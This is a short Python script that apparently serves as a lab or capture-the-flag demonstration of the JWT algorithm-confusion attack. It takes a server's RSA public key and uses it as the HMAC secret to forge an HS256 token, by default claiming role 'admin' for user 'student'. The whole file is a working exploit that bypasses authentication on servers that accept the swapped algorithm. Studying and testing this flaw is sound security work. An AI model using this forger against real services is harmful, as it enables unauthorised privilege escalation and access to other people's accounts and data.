#!/usr/bin/env python3
"""Forge an HS256 JWT signed with an RSA public key PEM (algorithm-confusion demo)."""

import base64
import hashlib
import hmac
import json
import sys


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def main() -> None:
    if len(sys.argv) not in (2, 4):
        print(f"usage: {sys.argv[0]} PUBLIC_KEY.pem [USERNAME ROLE]", file=sys.stderr)
        sys.exit(2)

    with open(sys.argv[1], "rb") as f:
        public_key = f.read()
    username = sys.argv[2] if len(sys.argv) == 4 else "student"
    role = sys.argv[3] if len(sys.argv) == 4 else "admin"

    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64url(json.dumps({"username": username, "role": role}, separators=(",", ":")).encode())
    signing_input = f"{header}.{payload}"
    signature = hmac.new(public_key, signing_input.encode(), hashlib.sha256).digest()
    print(f"{signing_input}.{b64url(signature)}")


if __name__ == "__main__":
    main()
